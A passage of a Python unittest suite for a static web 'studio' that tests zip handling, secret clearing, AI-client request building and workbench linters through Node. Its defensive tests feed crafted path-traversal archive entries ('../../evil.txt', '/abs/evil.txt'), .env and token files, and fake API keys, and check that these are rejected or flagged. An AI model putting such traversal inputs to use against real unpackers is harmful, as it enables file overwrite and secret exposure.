from __future__ import annotations

import hashlib
import io
import json
import re
import shutil
import subprocess
import sys
import unittest
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

import build_evidence as ev  # noqa: E402

WEB_DIR = ROOT / "web"
SAMPLE_PATH = WEB_DIR / "fixtures" / "evidence.sample.json"
SCHEMA_PATH = WEB_DIR / "fixtures" / "evidence.schema.json"
REGISTRY_PATH = ROOT / "hosts.registry.json"

INDEX_REQUIRED_IDS = {
    "search",
    "host-list",
    "install-card",
    "content-card",
    "verify-panel",
    "quick-paste-btn",
    "quick-paste-drawer",
}
COMPARE_REQUIRED_IDS = {
    "select-left",
    "select-right",
    "diff-summary",
    "head-left",
    "body-left",
    "head-right",
    "body-right",
}
EVIDENCE_REQUIRED_IDS = {
    "generated-at",
    "sample-banner",
    "checks",
    "prompts-table",
    "repo-version",
}
WORKSHOP_REQUIRED_IDS = {
    "ws-template",
    "ws-name",
    "ws-goal",
    "ws-editor",
    "ws-strict",
    "ws-check",
    "ws-sandbox",
    "ws-target-host",
    "ws-pack",
    "ws-wb-switcher",
    "ws-theme-btn",
    "ws-config-btn",
    "ws-config-drawer",
    "ws-archetypes",
    "ws-file-tabs",
    "ws-ai-generate",
    "ws-autofix",
    "ws-download-zip",
    "ws-ui-iframe",
    "ws-reuse-check",
    "ws-reuse-panel",
    "ws-import-btn",
    "ws-import-input",
    "ws-showcase",
    "ws-project-bar",
    "ws-project-select",
    "ws-project-save",
    "ws-stage-workflow",
    "ws-wf-graph",
}
EXTERNAL_REF_RE = re.compile(r"""(?:src|href)\s*=\s*["']https?://""", re.IGNORECASE)


def extract_html_ids(html: str) -> set[str]:
    return set(re.findall(r"""\bid\s*=\s*["']([^"']+)["']""", html))


class TestWebContract(unittest.TestCase):
    """门禁 3：静态站 HTML 元素 id、零外部请求约束、hosts.js 54 宿主覆盖与 evidence 数据契约校验。"""

    def test_index_compare_and_evidence_dom_ids_exist(self):
        index_html = (WEB_DIR / "index.html").read_text(encoding="utf-8")
        compare_html = (WEB_DIR / "compare.html").read_text(encoding="utf-8")
        evidence_html = (WEB_DIR / "evidence.html").read_text(encoding="utf-8")
        workshop_html = (WEB_DIR / "workshop.html").read_text(encoding="utf-8")

        self.assertTrue(INDEX_REQUIRED_IDS.issubset(extract_html_ids(index_html)))
        self.assertTrue(COMPARE_REQUIRED_IDS.issubset(extract_html_ids(compare_html)))
        self.assertTrue(EVIDENCE_REQUIRED_IDS.issubset(extract_html_ids(evidence_html)))
        self.assertTrue(WORKSHOP_REQUIRED_IDS.issubset(extract_html_ids(workshop_html)))

    def test_static_pages_have_zero_external_network_assets(self):
        html_files = [ROOT / "index.html", *sorted(WEB_DIR.glob("*.html"))]
        for html_file in html_files:
            text = html_file.read_text(encoding="utf-8")
            no_anchors = re.sub(r"<a\b[^>]*>", "", text, flags=re.IGNORECASE)
            self.assertIsNone(
                EXTERNAL_REF_RE.search(no_anchors),
                f"{html_file.name} 存在外部网络资源引用（违反零外部请求约束）",
            )

    def test_workshop_html_loads_workflow_workbench_and_switcher(self):
        workshop_html = (WEB_DIR / "workshop.html").read_text(encoding="utf-8")
        self.assertIn('data-wb="workflow"', workshop_html)
        self.assertIn("8 大生态", workshop_html)
        idx_plugin = workshop_html.find("assets/wb-plugin.js")
        idx_workflow = workshop_html.find("assets/wb-workflow.js")
        idx_ai = workshop_html.find("assets/ai-client.js")
        self.assertGreater(idx_plugin, -1)
        self.assertGreater(idx_workflow, idx_plugin)
        self.assertGreater(idx_ai, idx_workflow)

    def test_hosts_js_covers_all_registered_hosts(self):
        registry = json.loads(REGISTRY_PATH.read_text(encoding="utf-8"))
        hosts_js = (WEB_DIR / "assets" / "hosts.js").read_text(encoding="utf-8")
        match = re.search(r"var HOSTS = (\[.*?\]);\nvar PREVIEWS =", hosts_js, re.DOTALL)
        self.assertIsNotNone(match, "web/assets/hosts.js 缺少 var HOSTS 数组")
        assert match is not None
        exported = json.loads(match.group(1))
        self.assertEqual(
            [h["slug"] for h in exported],
            [h["slug"] for h in registry["hosts"]],
        )

    def test_evidence_sample_matches_schema(self):
        sample = json.loads(SAMPLE_PATH.read_text(encoding="utf-8"))
        schema = json.loads(SCHEMA_PATH.read_text(encoding="utf-8"))
        self.assertEqual(ev.validate_evidence_payload(sample, schema), [])
        self.assertTrue(sample["sample"])

    def test_generated_evidence_js_matches_schema(self):
        ev_js = (WEB_DIR / "assets" / "evidence.js").read_text(encoding="utf-8")
        match = re.search(r"var EVIDENCE = (\{.*\});\s*$", ev_js, re.DOTALL)
        self.assertIsNotNone(match, "web/assets/evidence.js 缺少 var EVIDENCE 对象")
        assert match is not None
        parsed = json.loads(match.group(1))
        self.assertEqual(ev.validate_evidence_payload(parsed), [])

    def test_build_evidence_live_payload_matches_schema(self):
        payload = ev.build_evidence(skip_tests=True)
        self.assertEqual(ev.validate_evidence_payload(payload), [])
        self.assertFalse(payload["sample"])
        by_id = {c["id"]: c for c in payload["checks"]}
        self.assertEqual(by_id["localized-canonical"]["status"], "pass")
        self.assertEqual(by_id["prompt-digests"]["status"], "pass")
        self.assertEqual(by_id["version-sync"]["status"], "pass")
        self.assertEqual(by_id["release-bundle"]["status"], "unverified")
        self.assertEqual(by_id["offline-tests"]["status"], "unverified")
        self.assertEqual(len(payload["prompts"]), 4)
        self.assertTrue(all(p["match"] is True for p in payload["prompts"]))

    def test_studio_core_js_exports_and_runtime_contracts(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        text = core_path.read_text(encoding="utf-8")
        for symbol in (
            "RBBStudioCore",
            "sha256Hex",
            "createZipBytes",
            "PROVIDER_PRESETS",
            "ConfigStore",
            "buildAiIntegrationSnippets",
        ):
            self.assertIn(symbol, text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const mem = {};\n"
            "const storage = { getItem: k => mem[k] || null, setItem: (k, v) => { mem[k] = String(v); }, removeItem: k => { delete mem[k]; } };\n"
            "const ctx = { TextEncoder, Uint8Array, Uint32Array, DataView, Blob, localStorage: storage, sessionStorage: storage };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore;\n"
            "const files = {'demo/SKILL.md': '# demo\\n', 'demo/说明.txt': '中文UTF-8内容🚀'};\n"
            "const zipA = Array.from(C.createZipBytes(files));\n"
            "const zipB = Array.from(C.createZipBytes(files));\n"
            "C.ConfigStore.save({ provider: 'deepseek', apiKey: 'sk-ds', apiKeys: { deepseek: 'sk-ds', openai: 'sk-oai' }, githubToken: 'ghp_x' });\n"
            "const cleared = C.ConfigStore.clearSecrets();\n"
            "const out = {\n"
            "  hashes: {\n"
            "    empty: C.sha256Hex(''),\n"
            "    abc: C.sha256Hex('abc'),\n"
            "    zh: C.sha256Hex('中文技能测试🚀')\n"
            "  },\n"
            "  zipDeterministic: JSON.stringify(zipA) === JSON.stringify(zipB),\n"
            "  zipBytes: zipA,\n"
            "  presetCount: C.PROVIDER_PRESETS.length,\n"
            "  ollamaReady: C.ConfigStore.isReady({provider:'ollama',baseUrl:'http://127.0.0.1:11434/v1',model:'qwen2.5',apiKey:''}),\n"
            "  openaiEmptyReady: C.ConfigStore.isReady({provider:'openai',baseUrl:'https://api.openai.com/v1',model:'gpt-4o-mini',apiKey:''}),\n"
            "  snippets: C.buildAiIntegrationSnippets().map(s => s.id),\n"
            "  claudeSnippet: (C.buildAiIntegrationSnippets().find(s => s.id === 'claude-code') || {}).code || '',\n"
            "  defaultHasApiKeys: typeof C.defaultConfig().apiKeys === 'object',\n"
            "  clearedApiKey: cleared.apiKey,\n"
            "  clearedApiKeys: cleared.apiKeys,\n"
            "  clearedGh: cleared.githubToken\n"
            "};\n"
            "process.stdout.write(JSON.stringify(out));\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(res["hashes"]["empty"], hashlib.sha256(b"").hexdigest())
        self.assertEqual(res["hashes"]["abc"], hashlib.sha256(b"abc").hexdigest())
        self.assertEqual(res["hashes"]["zh"], hashlib.sha256("中文技能测试🚀".encode("utf-8")).hexdigest())
        self.assertTrue(res["zipDeterministic"])
        self.assertGreaterEqual(res["presetCount"], 6)
        self.assertTrue(res["ollamaReady"])
        self.assertFalse(res["openaiEmptyReady"])
        self.assertTrue({"claude-code", "cursor", "codex", "dsh", "http", "chat"}.issubset(set(res["snippets"])))
        self.assertIn("PYTHONPATH=", res["claudeSnippet"])
        self.assertIn("-m mcp.server", res["claudeSnippet"])
        self.assertTrue(res["defaultHasApiKeys"])
        self.assertEqual(res["clearedApiKey"], "")
        self.assertEqual(res["clearedApiKeys"], {})
        self.assertEqual(res["clearedGh"], "")

        raw_zip = bytes(res["zipBytes"])
        with zipfile.ZipFile(io.BytesIO(raw_zip), "r") as zf:
            self.assertIsNone(zf.testzip())
            self.assertEqual(sorted(zf.namelist()), ["demo/SKILL.md", "demo/说明.txt"])
            self.assertEqual(zf.read("demo/SKILL.md").decode("utf-8"), "# demo\n")
            self.assertEqual(zf.read("demo/说明.txt").decode("utf-8"), "中文UTF-8内容🚀")

    def test_studio_core_zip_unpacker_security_and_deflate(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        text = core_path.read_text(encoding="utf-8")
        self.assertIn("readStoredZipBytes", text)
        self.assertIn("readZipBytes", text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        stored_buf = io.BytesIO()
        with zipfile.ZipFile(stored_buf, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("demo/SKILL.md", "---\nname: demo\ndescription: ok\n---\n# demo\n")
            zf.writestr("demo/说明.txt", "中文UTF-8内容🚀")
            zf.writestr("../../evil.txt", "pwned")
            zf.writestr("/abs/evil.txt", "pwned")
            zf.writestr("demo/.env", "SECRET=12345")
            zf.writestr("demo/token.json", '{"token":"secret"}')
            zf.writestr("demo/bin.dat", b"abc\x00def")

        deflated_buf = io.BytesIO()
        with zipfile.ZipFile(deflated_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("my-skill/SKILL.md", "---\nname: deflated-skill\ndescription: deflate ok\n---\n# body\n")
            zf.writestr("my-skill/references/指南.md", "压缩包测试内容 " * 40)

        many_buf = io.BytesIO()
        with zipfile.ZipFile(many_buf, "w", compression=zipfile.ZIP_STORED) as zf:
            for idx in range(5):
                zf.writestr(f"pkg/f{idx}.txt", f"file {idx}\n")

        big_buf = io.BytesIO()
        with zipfile.ZipFile(big_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("pkg/big.txt", "A" * 4096)

        payload = {
            "stored": list(stored_buf.getvalue()),
            "deflated": list(deflated_buf.getvalue()),
            "many": list(many_buf.getvalue()),
            "big": list(big_buf.getvalue()),
        }

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const payload = JSON.parse(fs.readFileSync(0, 'utf8'));\n"
            "const ctx = { TextEncoder, TextDecoder, Uint8Array, Uint32Array, DataView, Blob };\n"
            "if (typeof DecompressionStream !== 'undefined') ctx.DecompressionStream = DecompressionStream;\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore;\n"
            "(async () => {\n"
            "  const storedRes = C.readStoredZipBytes(new Uint8Array(payload.stored));\n"
            "  const deflatedRes = await C.readZipBytes(new Uint8Array(payload.deflated));\n"
            "  const manyRes = await C.readZipBytes(new Uint8Array(payload.many), { maxFiles: 3 });\n"
            "  const bigRes = await C.readZipBytes(new Uint8Array(payload.big), { maxTotalBytes: 1024 });\n"
            "  const truncatedRes = C.readStoredZipBytes(new Uint8Array([0x50, 0x4b, 0x03, 0x04, 0x00]));\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    hasDecompressionStream: typeof DecompressionStream !== 'undefined',\n"
            "    storedRes,\n"
            "    deflatedRes,\n"
            "    manyRes,\n"
            "    bigRes,\n"
            "    truncatedWarnings: truncatedRes.warnings\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run(
            [node, "-e", script],
            input=json.dumps(payload),
            capture_output=True,
            text=True,
            encoding="utf-8",
            check=True,
        )
        res = json.loads(proc.stdout)

        self.assertEqual(
            res["storedRes"]["files"],
            {
                "SKILL.md": "---\nname: demo\ndescription: ok\n---\n# demo\n",
                "说明.txt": "中文UTF-8内容🚀",
            },
        )
        skipped_paths = [s["path"] for s in res["storedRes"]["skipped"]]
        self.assertIn("../../evil.txt", skipped_paths)
        self.assertIn("/abs/evil.txt", skipped_paths)
        self.assertIn("demo/.env", skipped_paths)
        self.assertIn("demo/token.json", skipped_paths)
        self.assertIn("demo/bin.dat", skipped_paths)

        self.assertTrue(res["hasDecompressionStream"], "Node DecompressionStream('deflate-raw') required")
        self.assertEqual(
            res["deflatedRes"]["files"],
            {
                "SKILL.md": "---\nname: deflated-skill\ndescription: deflate ok\n---\n# body\n",
                "references/指南.md": "压缩包测试内容 " * 40,
            },
        )
        self.assertEqual(res["deflatedRes"]["warnings"], [])

        self.assertEqual(len(res["manyRes"]["files"]), 3)
        self.assertTrue(any("maxFiles=3" in w for w in res["manyRes"]["warnings"]))

        self.assertEqual(res["bigRes"]["files"], {})
        self.assertTrue(any("maxTotalBytes=1024" in w for w in res["bigRes"]["warnings"]))

        self.assertTrue(len(res["truncatedWarnings"]) >= 1)

    def test_skill_workbench_js_runtime_contracts(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        skill_path = WEB_DIR / "assets" / "wb-skill.js"
        text = skill_path.read_text(encoding="utf-8")
        for symbol in (
            "RBBSkillWorkbench",
            "ARCHETYPES",
            "scaffold",
            "lint",
            "autoFix",
            "compileForHost",
            "runSandbox",
        ):
            self.assertIn(symbol, text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { TextEncoder, Uint8Array, Uint32Array, DataView, Blob };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(skill_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore;\n"
            "const S = ctx.RBBSkillWorkbench;\n"
            "const sc = S.scaffold({ name: 'Demo Skill', archetype: 'tool-skill', goal: 'Audit repo dependencies cleanly' });\n"
            "const lintOk = S.lint(sc.files, { strict: true });\n"
            "const badLint = S.lint({ 'SKILL.md': '---\\nname: Bad_Name\\ndescription: ' + 'x'.repeat(550) + '\\n---\\n\\nAPI_KEY=\"sk-123456789012345678901234\"\\n' }, { strict: true });\n"
            "const fixed = S.autoFix({ 'SKILL.md': '---\\r\\nname: Bad_Name\\r\\ndescription: ' + 'x'.repeat(550) + '\\r\\n---\\r\\n\\r\\n# Body\\r\\n' });\n"
            "const fixedLint = S.lint(fixed.files, { strict: true });\n"
            "const compCursor = S.compileForHost(sc.files['SKILL.md'], { slug: 'cursor', name: 'Cursor', variant: 'cursor_mdc', target: '.cursor/rules/<slug>.mdc', budget: { unit: 'chars', field: 'description', limit: 500 } }, sc.files);\n"
            "const compChat = S.compileForHost(sc.files['SKILL.md'], { slug: 'chatgpt', name: 'ChatGPT', variant: 'chat_prompt', target: 'Custom Instructions', budget: { unit: 'chars', field: 'file', limit: 1500 } }, sc.files);\n"
            "const multiSkill = '---\\r\\nname: Bad_Name\\r\\ndescription: >\\r\\n  First line of summary\\r\\n  second line of summary\\r\\n---\\r\\n\\r\\n<!-- RBB:INVARIANTS -->\\r\\n1. Always keep core rule intact.\\r\\n2. Never silently chop guardrails.\\r\\n<!-- /RBB:INVARIANTS -->\\r\\n\\r\\n' + 'Extra filler line.\\r\\n'.repeat(20);\n"
            "const fixedMulti = S.autoFix({ 'SKILL.md': multiSkill });\n"
            "const fixedMultiFm = S.parseFrontmatter(fixedMulti.files['SKILL.md']);\n"
            "const tightChat = S.compileForHost(fixedMulti.files['SKILL.md'], { slug: 'chatgpt', name: 'ChatGPT', variant: 'chat_prompt', target: 'Custom Instructions', budget: { unit: 'chars', field: 'file', limit: 120 } }, fixedMulti.files);\n"
            "const sb = S.runSandbox(sc.files, { strict: true });\n"
            "const zipBytes = Array.from(C.createZipBytes(compCursor.zipFiles));\n"
            "process.stdout.write(JSON.stringify({\n"
            "  slug: sc.slug,\n"
            "  fileKeys: Object.keys(sc.files).sort(),\n"
            "  lintOk: lintOk.ok,\n"
            "  badCodes: badLint.issues.map(i => i.code).sort(),\n"
            "  fixedOk: fixedLint.ok,\n"
            "  fixedActions: fixed.actions.length,\n"
            "  fixedMultiText: fixedMulti.files['SKILL.md'],\n"
            "  fixedMultiDesc: fixedMultiFm ? fixedMultiFm.description : '',\n"
            "  tightChatContent: tightChat.content,\n"
            "  tightChatBudgetOk: tightChat.budget.ok,\n"
            "  tightChatOverflow: tightChat.guardrailOverflow,\n"
            "  cursorFile: compCursor.filename,\n"
            "  cursorSha: compCursor.sha256,\n"
            "  cursorContent: compCursor.content,\n"
            "  chatWithinBudget: compChat.budget.ok,\n"
            "  sandboxOk: sb.ok,\n"
            "  sandboxSteps: sb.steps.length,\n"
            "  zipBytes\n"
            "}));\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(res["slug"], "demo-skill")
        self.assertEqual(
            res["fileKeys"],
            ["SKILL.md", "references/checklist.md", "scripts/demo-skill.py", "tests/test_smoke.py"],
        )
        self.assertTrue(res["lintOk"])
        self.assertIn("INVALID_NAME_FORMAT", res["badCodes"])
        self.assertIn("DESCRIPTION_OVER_DSH_LIMIT", res["badCodes"])
        self.assertIn("HARDCODED_SECRET", res["badCodes"])
        self.assertTrue(res["fixedOk"])
        self.assertGreaterEqual(res["fixedActions"], 3)
        self.assertIn("description: >\n  First line of summary\n  second line of summary", res["fixedMultiText"])
        self.assertEqual(res["fixedMultiDesc"], "First line of summary second line of summary")
        self.assertIn("<!-- RBB:INVARIANTS -->", res["tightChatContent"])
        self.assertIn("<!-- /RBB:INVARIANTS -->", res["tightChatContent"])
        self.assertIn("Never silently chop guardrails.", res["tightChatContent"])
        self.assertFalse(res["tightChatBudgetOk"])
        self.assertTrue(res["tightChatOverflow"])
        self.assertEqual(res["cursorFile"], "demo-skill.mdc")
        self.assertEqual(res["cursorSha"], hashlib.sha256(res["cursorContent"].encode("utf-8")).hexdigest())
        self.assertTrue(res["chatWithinBudget"])
        self.assertTrue(res["sandboxOk"])
        self.assertEqual(res["sandboxSteps"], 7)

        with zipfile.ZipFile(io.BytesIO(bytes(res["zipBytes"])), "r") as zf:
            self.assertIsNone(zf.testzip())
            self.assertEqual(zf.namelist(), ["cursor/demo-skill.mdc"])

    def test_ai_client_js_runtime_contracts(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        skill_path = WEB_DIR / "assets" / "wb-skill.js"
        ai_path = WEB_DIR / "assets" / "ai-client.js"
        text = ai_path.read_text(encoding="utf-8")
        for symbol in (
            "RBBAiClient",
            "buildRequest",
            "extractResponseText",
            "parseMultiFileResponse",
            "buildSystemPrompt",
            "callChat",
            "testConnection",
            "generateArtifact",
            "repairArtifact",
        ):
            self.assertIn(symbol, text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { TextEncoder, Uint8Array, Uint32Array, DataView, Blob, setTimeout, clearTimeout, URL };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(skill_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(ai_path))}, 'utf8'), ctx);\n"
            "const A = ctx.RBBAiClient;\n"
            "const S = ctx.RBBSkillWorkbench;\n"
            "(async () => {\n"
            "  const reqOai = A.buildRequest({ provider: 'ollama', baseUrl: 'http://127.0.0.1:11434/v1', model: 'qwen2.5', apiKey: '' }, [{ role: 'user', content: 'hi' }]);\n"
            "  const reqAnt = A.buildRequest({ provider: 'anthropic', baseUrl: 'https://api.anthropic.com/v1', model: 'claude-3-5-sonnet-latest', apiKey: 'sk-ant-secret' }, [{ role: 'system', content: 'sys' }, { role: 'user', content: 'hi' }]);\n"
            "  const reqGem = A.buildRequest({ provider: 'gemini', baseUrl: 'https://generativelanguage.googleapis.com/v1beta', model: 'gemini-2.5-flash', apiKey: 'AIzaSecretKey123456' }, [{ role: 'user', content: 'hi' }]);\n"
            "  const parsed = A.parseMultiFileResponse('===FILE: ../evil.txt===\\nbad\\n===FILE: SKILL.md===\\n```markdown\\n---\\nname: ok-skill\\n---\\n```\\n', 'SKILL.md');\n"
            "  let calls = 0;\n"
            "  const mockFetch = async () => {\n"
            "    calls += 1;\n"
            "    const content = calls === 1\n"
            "      ? '===FILE: SKILL.md===\\n---\\nname: Bad_Name\\n---\\n# draft'\n"
            "      : '===FILE: SKILL.md===\\n---\\nname: ok-skill\\nlicense: MIT\\ndescription: Clean skill\\n---\\n# ok-skill\\n';\n"
            "    const body = JSON.stringify({ choices: [{ message: { content } }] });\n"
            "    return { ok: true, status: 200, json: async () => JSON.parse(body), text: async () => body };\n"
            "  };\n"
            "  const gen = await A.generateArtifact({ provider: 'openai', baseUrl: 'https://api.openai.com/v1', model: 'gpt-4o-mini', apiKey: 'sk-test-secret-123456' }, {\n"
            "    workbenchId: 'skill', archetypeId: 'workflow-skill', name: 'ok-skill', goal: 'Clean skill', lintFn: S.lint, strict: true, fetchImpl: mockFetch\n"
            "  });\n"
            "  const existingFiles = { 'SKILL.md': '---\\nname: keep-me\\ndescription: Keep existing\\n---\\n# Keep\\n', 'references/notes.md': 'keep notes\\n' };\n"
            "  const emptyFetch = async () => ({ ok: true, status: 200, text: async () => JSON.stringify({ choices: [{ message: { content: '   ' } }] }) });\n"
            "  const refusalFetch = async () => ({ ok: true, status: 200, text: async () => JSON.stringify({ choices: [{ message: { content: \"I'm sorry, I cannot assist with that request.\" } }] }) });\n"
            "  const genEmpty = await A.generateArtifact({ provider: 'openai', baseUrl: 'https://api.openai.com/v1', model: 'gpt-4o-mini', apiKey: 'sk-test' }, { workbenchId: 'skill', currentFiles: existingFiles, fetchImpl: emptyFetch });\n"
            "  const genRefusal = await A.generateArtifact({ provider: 'openai', baseUrl: 'https://api.openai.com/v1', model: 'gpt-4o-mini', apiKey: 'sk-test' }, { workbenchId: 'skill', currentFiles: existingFiles, fetchImpl: refusalFetch });\n"
            "  const repRefusal = await A.repairArtifact({ provider: 'openai', baseUrl: 'https://api.openai.com/v1', model: 'gpt-4o-mini', apiKey: 'sk-test' }, { workbenchId: 'skill', files: existingFiles, fetchImpl: refusalFetch });\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    ollamaHasAuth: Boolean(reqOai.headers.Authorization || reqOai.headers.authorization),\n"
            "    antBrowserHeader: reqAnt.headers['anthropic-dangerous-direct-browser-access'],\n"
            "    gemKeyInUrl: reqGem.url.includes('AIzaSecretKey123456'),\n"
            "    gemKeyHeader: Boolean(reqGem.headers['x-goog-api-key']),\n"
            "    parsedKeys: Object.keys(parsed),\n"
            "    genOk: gen.ok,\n"
            "    genRepaired: gen.repaired,\n"
            "    calls,\n"
            "    genEmptyOk: genEmpty.ok,\n"
            "    genEmptyFiles: genEmpty.files,\n"
            "    genRefusalOk: genRefusal.ok,\n"
            "    genRefusalFiles: genRefusal.files,\n"
            "    repRefusalOk: repRefusal.ok,\n"
            "    repRefusalFiles: repRefusal.files\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertFalse(res["ollamaHasAuth"])
        self.assertEqual(res["antBrowserHeader"], "true")
        self.assertFalse(res["gemKeyInUrl"])
        self.assertTrue(res["gemKeyHeader"])
        self.assertEqual(res["parsedKeys"], ["SKILL.md"])
        self.assertTrue(res["genOk"])
        self.assertTrue(res["genRepaired"])
        self.assertEqual(res["calls"], 2)
        expected_existing = {
            "SKILL.md": "---\nname: keep-me\ndescription: Keep existing\n---\n# Keep\n",
            "references/notes.md": "keep notes\n",
        }
        self.assertFalse(res["genEmptyOk"])
        self.assertEqual(res["genEmptyFiles"], expected_existing)
        self.assertFalse(res["genRefusalOk"])
        self.assertEqual(res["genRefusalFiles"], expected_existing)
        self.assertFalse(res["repRefusalOk"])
        self.assertEqual(res["repRefusalFiles"], expected_existing)

    def test_ui_workbench_js_runtime_contracts(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        ui_path = WEB_DIR / "assets" / "wb-ui.js"
        text = ui_path.read_text(encoding="utf-8")
        for symbol in (
            "RBBUIWorkbench",
            "ARCHETYPES",
            "scaffold",
            "buildPreviewHtml",
            "lint",
            "autoFix",
            "runSandbox",
            "buildZipFiles",
        ):
            self.assertIn(symbol, text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { TextEncoder, Uint8Array, Uint32Array, DataView, Blob };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(ui_path))}, 'utf8'), ctx);\n"
            "const C = ctx.RBBStudioCore;\n"
            "const U = ctx.RBBUIWorkbench;\n"
            "const allOk = U.ARCHETYPES.every(a => {\n"
            "  const sc = U.scaffold({ name: 'Demo UI', archetype: a.id, goal: 'Zero CDN app' });\n"
            "  return U.lint(sc.files, { strict: true }).ok && U.runSandbox(sc.files, { strict: true }).ok;\n"
            "});\n"
            "const side = U.scaffold({ name: 'AI Panel', archetype: 'chrome-sidepanel', goal: 'Side panel helper' });\n"
            "const preview = U.buildPreviewHtml(side.files);\n"
            "const dollarPreview = U.buildPreviewHtml({\n"
            "  'index.html': '<!doctype html><html><head></head><body><div id=\"app\"></div></body></html>',\n"
            "  'styles.css': '.x::after { content: \"$& $$ $\\x27\"; }',\n"
            "  'app.js': 'const s = \"$& $$ $\\x27\"; console.log(s);'\n"
            "});\n"
            "const badLint = U.lint({ 'index.html': '<html><head><script src=\"https://cdn.example/x.js\"></script></head><body><script>eval(\"1\"); const k=\"sk-123456789012345678901234\";</script></body></html>' }, { strict: true });\n"
            "const fixed = U.autoFix({ 'index.html': '<html><head></head><body>Hi</body></html>' });\n"
            "const fixedOk = U.lint(fixed.files, { strict: true }).ok;\n"
            "const zipBytes = Array.from(C.createZipBytes(U.buildZipFiles(side.slug, side.files)));\n"
            "process.stdout.write(JSON.stringify({\n"
            "  archetypes: U.ARCHETYPES.map(a => a.id),\n"
            "  allOk,\n"
            "  previewHasStyle: preview.includes('<style>'),\n"
            "  previewHasScript: preview.includes('<script>'),\n"
            "  previewNoExternalCss: !preview.includes('href=\"styles.css\"'),\n"
            "  dollarCssIntact: dollarPreview.includes('.x::after { content: \"$& $$ $\\x27\"; }'),\n"
            "  dollarJsIntact: dollarPreview.includes('const s = \"$& $$ $\\x27\"; console.log(s);'),\n"
            "  dollarNoHeadDup: dollarPreview.split('</head>').length === 2,\n"
            "  badCodes: badLint.issues.map(i => i.code).sort(),\n"
            "  fixedOk,\n"
            "  zipBytes\n"
            "}));\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(len(res["archetypes"]), 5)
        self.assertTrue(res["allOk"])
        self.assertTrue(res["previewHasStyle"])
        self.assertTrue(res["previewHasScript"])
        self.assertTrue(res["previewNoExternalCss"])
        self.assertTrue(res["dollarCssIntact"])
        self.assertTrue(res["dollarJsIntact"])
        self.assertTrue(res["dollarNoHeadDup"])
        self.assertIn("EXTERNAL_CDN_ASSET", res["badCodes"])
        self.assertIn("UNSAFE_EVAL", res["badCodes"])
        self.assertIn("HARDCODED_SECRET", res["badCodes"])
        self.assertTrue(res["fixedOk"])

        with zipfile.ZipFile(io.BytesIO(bytes(res["zipBytes"])), "r") as zf:
            self.assertIsNone(zf.testzip())
            names = set(zf.namelist())
            self.assertIn("ai-panel/manifest.json", names)
            self.assertIn("ai-panel/standalone-preview.html", names)

    def test_plugin_workbench_js_runtime_contracts(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        plug_path = WEB_DIR / "assets" / "wb-plugin.js"
        text = plug_path.read_text(encoding="utf-8")
        for symbol in (
            "RBBPluginWorkbench",
            "ARCHETYPES",
            "scaffold",
            "lint",
            "autoFix",
            "runSandbox",
            "buildZipFiles",
        ):
            self.assertIn(symbol, text)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { TextEncoder, Uint8Array, Uint32Array, DataView, Blob };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
